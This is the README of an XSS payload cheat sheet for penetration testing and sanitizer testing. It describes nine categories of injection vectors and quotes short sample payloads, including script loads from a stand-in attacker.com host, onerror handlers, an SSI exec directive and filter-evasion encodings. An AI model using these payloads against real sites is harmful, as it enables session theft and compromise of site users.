# XSS Vectors Cheatsheet

A comprehensive collection of Cross-Site Scripting (XSS) payloads for penetration testing, bug bounty hunting, and security research. This cheat sheet merges multiple curated lists into a single, categorized reference.

**Sources:**
- [kurobeats' XSS Vectors Gist](https://gist.github.com/kurobeats/9a613c9ab68914312cbb415134795b45)
- [PortSwigger XSS Cheat Sheet](https://portswigger.net/web-security/cross-site-scripting/cheat-sheet)

**Total vectors:** 1,425+ across 9 categories.

> **⚠️ Sanitization:** All external domains and hostnames in the payloads have been replaced with **`beats.cx`** (a domain I own). All IP addresses (including obfuscated hex, octal, and dword formats) have been replaced with **`127.0.0.1`**. The original sources contained numerous unregistered or potentially malicious domains. This keeps the file safe to browse, copy, and share, and also gives you easy find-and-replace targets — swap `beats.cx` and `127.0.0.1` with your own controlled resources for testing.

---

## Categories

The `xss_vectors.txt` file is organized into sections delimited by `###` headers. Each section targets a different XSS injection context.

### 1. HTML Tag and Attribute Payloads (14 vectors)

Payloads that inject into raw HTML tag bodies or HTML attribute values. These work when user input lands directly inside an HTML tag (e.g., `<div>USER_INPUT</div>`) or attribute value without proper encoding. Techniques include:

- **Attribute-breaking sequences** — `'';!--"<XSS>=&{()}` escapes the attribute context and injects new markup.
- **Obfuscated `href` with `javascript:` protocol** — Uses decimal/hex HTML entities, mixed case (`jAvAsCrIpT`), or HTML-encoded colons to bypass naive `javascript:` keyword filters.
- **Obfuscated IP/URL representations** — Dotted-decimal, hex, octal, and dword IP formats (e.g., `http://0x42.0x0000066.0x7.0x93/`) to evade URL blocklists.
- **HTML-encoded payloads inside `data:` URIs** — `data:text/html;...` links containing fully HTML-entity-encoded `<script>` tags.
- **Legacy/deprecated attributes** — `datasrc`, `datafld`, `dataformatas` used with XML data islands in older IE.

> **Typical context:** `innerHTML` assignments, template engines without contextual escaping, reflected parameters inside tag bodies.

---

### 2. HTML Event-Handler Payloads (153 vectors)

The largest category of handler-based injections. These exploit HTML event handler attributes (`onload`, `onerror`, `onmouseover`, `onfocus`, etc.) to execute JavaScript when user input ends up inside an attribute value. Covers a vast range of DOM events — from common ones to obscure, browser-specific handlers.

**Common event handlers targeted:**
- **Window/document lifecycle:** `onload`, `onunload`, `onbeforeunload`, `onpagehide`, `onpageshow`, `onpagereveal`
- **Focus/blur:** `onfocus`, `onblur`, `onfocusin`, `onfocusout`
- **Mouse/pointer:** `onmouseover`, `onmouseenter`, `onmousemove`, `onclick`, `onauxclick`, `onpointercancel`
- **Keyboard:** `onkeydown`, `onkeyup`, `onkeypress`
- **Clipboard:** `oncopy`, `oncut`, `onpaste`, `onbeforecopy`, `onbeforecut`, `onbeforepaste`
- **Touch/webkit:** `ontouchcancel`, `onwebkitmouseforcechanged`, `onwebkitmouseforcedown`, `onwebkitmouseforceup`, `onwebkitmouseforcewillbegin`, `onwebkitwillrevealbottom`
- **Form-related:** `oninput`, `onchange`, `onsubmit`, `onreset`, `onformdata`, `onsearch`, `oninvalid`
- **Script execution:** `onafterscriptexecute`, `onbeforescriptexecute`
- **Misc:** `onscroll`, `onhashchange`, `onmessage`, `onerror`, `onsecuritypolicyviolation`, `ontoggle`, `onbeforetoggle`, `oncommand`

**Bypass techniques in this section:**
- HTML-entity-encoded event handlers (`&#13;`, `&#34;`, `&#62;`).
- Null bytes (`\x00`), whitespace (`\x09`, `\x0A`, `\x0B`, `\x0C`) inserted before event names.
- `javascript:` pseudo-protocol wrapping (`onload=javascript:alert(1)`).
- Exotic character sets (UTF-7 encoded payloads via `<META>` charset switching).
- Nested encoding with mixed decimal/hex HTML entities.
- Obfuscation with `\uXXXX` Unicode escapes and `String.fromCharCode()`.
- `<BODY>` tag with special characters after `onload` to evade naive regex filters.
- BBCode-style injections (`[color=red' onmouseover="alert('xss')"]`).

> **Typical context:** Reflected parameters inside HTML attributes, WAF bypass testing, DOM-based XSS where `innerHTML` is used with user-controlled data.

---

### 3. Media, Frames, and Image Payloads (404 vectors)

Payloads that exploit media elements (`<img>`, `<video>`, `<audio>`), `<iframe>`, `<embed>`, `<object>`, and `<marquee>`. These are among the most reliable XSS vectors because media tags fire events (`onerror`, `onload`) even when the resource fails to load.

**Key techniques:**
- **`<img>` with invalid/missing `src`** — Triggers `onerror` immediately: `<img src=x onerror=alert(1)>`.
- **Whitespace/control-char injection around `onerror`** — `\x09`, `\x0A`, `\x0B`, `\x0C`, `\x0D` between attribute name and value to evade regex.
- **Leading quote/payload confusion** — `"/><img/onerror=...` to break out of a prior attribute and inject a self-closing `<img>`.
- **`<video>`/`<audio>` with `onerror` and `src` attributes** — Same pattern as `<img>`, different tags.
- **`<iframe>` with `javascript:` in `src`** — Direct script execution: `<iframe src="javascript:alert(1)">`.
- **`<embed>` and `<object>` with `javascript:` in `src`/`data`** — Legacy plugin-based vectors.
- **`<marquee>` with event handlers** — Deprecated but still functional in some browsers.
- **`dynsrc` attribute** (legacy IE) — `<img dynsrc="javascript:alert(1)">`.
- **Nested element breakouts** — Complex payloads that close preceding tags, inject media elements, and re-open context.
- **Double-encoded HTML entities** — `&amp;lt;` etc., used when input is decoded multiple times.
- **Control characters in `src` URI** — Null bytes (`\0`) mid-URI: `java\0script:alert(1)`.
- **Generated via scripting languages** — `perl -e` one-liners that produce XSS payloads.

> **Typical context:** User avatar/profile image URLs, file upload previews, rich-text editors, comment sections allowing `<img>` tags.

---

### 4. Script, URL, and Resource-Loading Payloads (335 vectors)

Payloads that inject or abuse `<script>` tags, `javascript:` URLs, and external resource-loading mechanisms. This section covers direct script injection, dynamic code execution, and loading of attacker-controlled scripts.

**Key techniques:**
- **Direct `<script>` injection** — Breaking out of attribute context to insert full `<script>` blocks.
- **Obfuscated script tags** — Whitespace and control characters (`\x00`–`\x0C`) inside `<script>` to evade WAF signatures.
- **JavaScript protocol URIs** — `javascript:alert(1)` used in `src`, `href`, `action`, `formaction` attributes.
- **Nested `javascript:` blocks** — `javascript:javascript:alert(1)` (double wrapping) to bypass filters that strip a single `javascript:`.
- **External script inclusion** — `<script src="http://attacker.com/xss.js">` with various attribute obfuscations.
- **`eval()`-based dynamic execution** — Constructing payloads from string concatenation: `a="get";b="URL";...eval(a+b+c+d);`.
- **`<SCRIPT>` with junk attributes** — Misdirection to evade pattern-based filters; `<SCRIPT a=">" SRC="...">`.
- **Protocol-relative URLs** — `<SCRIPT SRC=//attacker.com/.j>` to inherit HTTP/HTTPS.
- **Script tag splitting/mutation** — `<scrscriptipt>alert(1)</scrscriptipt>` where overlapping tags confuse parsers.
- **`</script><script>alert(1)</script>`** — Closing a benign script block and opening a new one.
- **`document.write()` injection** — `<SCRIPT>document.write("<SCRI");</SCRIPT>PT SRC="...">` — splitting the `<SCRIPT` string.
- **`<IFRAME>` with `onmouseover`** — Combined frame + event handler payloads.
- **`import` expression in `<STYLE>`** — `@import"javascript:alert('XSS')"` in CSS context.
- **`<XSS>` custom tag with event handlers** — `<xss autofocus tabindex=1 onfocus=alert(1)>`.

> **Typical context:** Template injection, JSONP endpoints, URL parameters rendered in `<script>` context, CSP bypass attempts.

---

### 5. CSS and Style Payloads (222 vectors)

Payloads that exploit CSS and `<style>` contexts to execute JavaScript. These leverage browser-specific features like CSS `expression()` (legacy IE), `-moz-binding` (legacy Firefox), `@import`, and CSS injection via `style=` attributes.

**Key techniques:**
- **`expression()` (IE 5–7)** — CSS `expression()` allows arbitrary JavaScript in CSS property values: `xss:expression(alert('XSS'))`.
- **`-o-link-source` (Opera)** — Opera-specific CSS property that can trigger JavaScript.
- **`behavior:url(#default#time2)` (IE)** — IE DHTML behaviors via CSS: `behavior:url(#default#time2)` with `onbegin`.
- **`@import` with `javascript:` URI** — `<STYLE>@import"javascript:alert('XSS')";</STYLE>`.
- **Inline `style=` attribute injection** — Breaking out with quotes and injecting CSS-based JS execution.
- **`-moz-binding` (Firefox)** — Mozilla XBL binding for script execution (legacy).
- **`<LINK>` stylesheet inclusion** — `<LINK REL="stylesheet" HREF="http://attacker.com/xss.css">` — CSS injection via external resources.
- **`<STYLE>` with `TYPE="text/javascript"`** — Treating style content as JavaScript.
- **Browser-specific CSS property escapes** — `\x3B`, `\x7D`, `\x22` to escape CSS parser context.
- **Double-encoded vectors** — `&lt;/br style=a:expression(alert())&gt;` for contexts decoded twice.
- **Nested style/script confusion** — SVG `<style>` with `-o-link-source` referencing `javascript:`.
- **Comment-based CSS obfuscation** — `xss:e/**/xpression(alert('XSS'))` to break keyword filters.

> **Typical context:** User-customizable themes, CSS-in-HTML injection, email clients with CSS rendering, profile page customization.

---

### 6. SVG, MathML, XML, and Namespace Payloads (59 vectors)

Payloads that leverage SVG, MathML, XML data islands, and namespace manipulation. These are effective in contexts where HTML filtering is strict but XML-based tags are overlooked, or where SVG/MathML elements are allowed inside HTML (HTML5).

**Key techniques:**
- **`<svg>` with embedded `<script>`** — SVGs can contain `<script>` elements that execute in SVG context.
- **`<svg><style>` event handlers** — SVG `<style>` with CSS-based execution.
- **XML data islands (legacy IE)** — `<XML ID=xss>` with `<IMG SRC="javascript:...">` inside, combined with `<SPAN DATASRC="#xss" DATAFLD="B" DATAFORMATAS="HTML">` to render.
- **`<![CDATA[...]]>` sections** — Splitting `javascript:` across CDATA sections: `<![CDATA[<IMG SRC="javas]]><![CDATA[cript:...">]]>`.
- **XML namespace declarations** — `<HTML xmlns:xss>` with namespace-based injections.
- **`<XML>` with `src` attribute** — Loading external XML that contains script.
- **`<!-- -->` comment-based breaks** — `<IMG SRC="javas<!-- -->cript:alert(1)">` to break `javascript:` keyword filters.
- **`<xml>` with `onPropertyChange`** — Legacy IE XML events.
- **MathML elements** — `<math>` with event handlers for MathML-aware parsers.

> **Typical context:** Rich-text editors allowing SVG, file upload as SVG, XML-based APIs, applications using XHTML, DOM-based XSS in SVG-heavy applications.

---

### 7. Forms and Interactive Controls (64 vectors)

Payloads that exploit `<form>`, `<input>`, `<button>`, `<textarea>`, `<select>`, `<details>`, `<dialog>`, and popover elements. These leverage form actions, button behaviors, and newer HTML5 interactive element APIs.

**Key techniques:**
- **`formaction` attribute** — Overriding a `<form>` action on `<button>` or `<input>`: `formaction="javascript:alert(1)"`.
- **Form lifecycle events** — `onforminput`, `onformchange`, `onformdata`, `onsubmit`, `onreset`.
- **`<input>` event handlers** — `onfocus`, `onblur`, `oninput`, `onchange`, `onsearch`, `oninvalid`, `onselect`, `onauxclick`.
- **`<textarea>` events** — `oninput`, `onchange`, `onselect`, `onpaste`, `onbeforecopy`, `onbeforecut`.
- **`<select>` with `onchange`** — Triggers when selection changes.
- **`<details>` with `ontoggle`** — The HTML5 disclosure element with event handler.
- **`<dialog>` with `onclose`** — Modal dialog events.
- **Popover API** — `popovertarget` with `ontoggle`/`onbeforetoggle`.
- **`command` and `commandfor`** — New HTML5 command attributes for declarative interactivity.
- **`<button>` with `autofocus` and `onfocus`** — Auto-triggered execution.
- **`<input type="image">` with `src`/`dynsrc`** — Image inputs that can load `javascript:` URIs.
- **`<input>` with `type="file"` and `oncancel`** — File input cancellation event.
- **`<isindex>` with `formaction`** — Deprecated element with form action capability.
- **Scroll-based execution** — `<body onscroll=...>` with enough content to scroll, plus an `autofocus` input.

> **Typical context:** HTML-injection in form-heavy applications, URL parameters reflected in form attributes, HTML sanitizer bypass for interactive elements.

---

### 8. Network, Redirects, and URL Payloads (8 vectors)

Payloads related to server-side redirects, URL manipulation, and JavaScript-in-URL vectors. These target HTTP redirect configurations and URL parsing edge cases.

**Key techniques:**
- **JavaScript-in-URL subdomain** — `http://www.<script>alert(1)</script>.com` — exploiting URL parsers that don't validate hostnames.
- **URL parameter injection** — Appending XSS vectors into URL query strings.
- **Redirect directive injection** — `Redirect 302 /a.jpg http://victimsite.com/admin.asp&deleteuser` — injecting into Apache `.htaccess` style redirect rules.
- **External script via `src` attribute** — `src="http://www.site.com/XSS.js"` — loading remote attacker scripts.

> **Typical context:** `.htaccess` misconfigurations, open redirect chaining, server-side URL construction without validation.

---

### 9. Miscellaneous Payloads (166 vectors)

A catch-all for edge cases, exotic encodings, platform-specific exploits, and unusual vectors that don't fit neatly into other categories. This is often the most creative section.

**Key techniques:**
- **URL-encoded payloads** — `%22%3e%3cscript%3ealert('XSS')%3c/script%3e` and double-encoded `%253Cscript%253E...`.
- **Character-set-based bypasses** — UTF-7 (`%BCscript%BE...`), full-width Unicode (`%uff1cscript%uff1e`).
- **Server-Side Includes (SSI)** — `<!--#exec cmd="..."-->` for systems with SSI enabled.
- **Conditional comments (IE)** — `<!--[if gte IE 4]><SCRIPT>alert('XSS')</SCRIPT><![endif]-->`.
- **CRLF/newline injection** — `&#x0A;`, `&#x0D;` within HTML attributes to break parsing.
- **`<LAYER>` (legacy Netscape)** — Obsolete but historically relevant.
- **Perl-generated payloads** — `perl -e` one-liners that produce XSS vectors with embedded null bytes.
- **Overlapping/malformed tags** — `<scrscriptipt>alert(1)</scrscriptipt>` — tags that confuse simple parsers.
- **VBscript/ActiveX** — `Execute(MsgBox(chr(88)&chr(83)&chr(83)))<` — for legacy IE environments.
- **`<WBR>` tag splitting** — Inserting `<WBR>` (word-break-opportunity) inside HTML entity sequences to evade string-matching filters.
- **HTML entity encodings of every character** — Both decimal (`&#106;`) and hex (`&#x6A;`) forms for `javascript:`.
- **`<EMBED>` and `<OBJECT>` with `AllowScriptAccess`** — Flash/ActiveX-based script execution.
- **Multiline/commented vectors** — `//<form/action=...` to exploit JavaScript comment contexts.
- **Empty/whitespace delimiters** — Null bytes and vertical tabs between tag names and attributes.
- **UTF-8 mojibake/garbled text** — `ÃƒÆ’...` sequences that decode to valid tags with certain charset misinterpretations.

> **Typical context:** Multistage decoding, charset mismatches, WAF/IDS evasion, legacy browser testing, creative filter bypass research.

---

## Usage

Browse `xss_vectors.txt` for payloads organized by injection context. Each `###` header marks the start of a new category. Use these vectors for:

- **Penetration testing** — Identify XSS vulnerabilities in web applications.
- **Bug bounty hunting** — Test WAF bypass techniques and edge cases.
- **Filter/sanitizer testing** — Validate that HTML sanitizers correctly handle exotic vectors.
- **Security research** — Study encoding, parsing differentials, and browser quirks.

**Easy customization:** All external domains have been replaced with `beats.cx` and all IP addresses with `127.0.0.1`. Run a simple find-and-replace to swap either with your own server or a local test domain to adapt every payload for your testing environment.

## Contributing

Pull requests are welcome. Please add new vectors under the most relevant `###` category header, or propose a new category if none fits. **Please use `beats.cx` for any domain/hostname placeholders** in submitted payloads to keep the file safe and consistent.

## License

See [LICENSE](LICENSE).

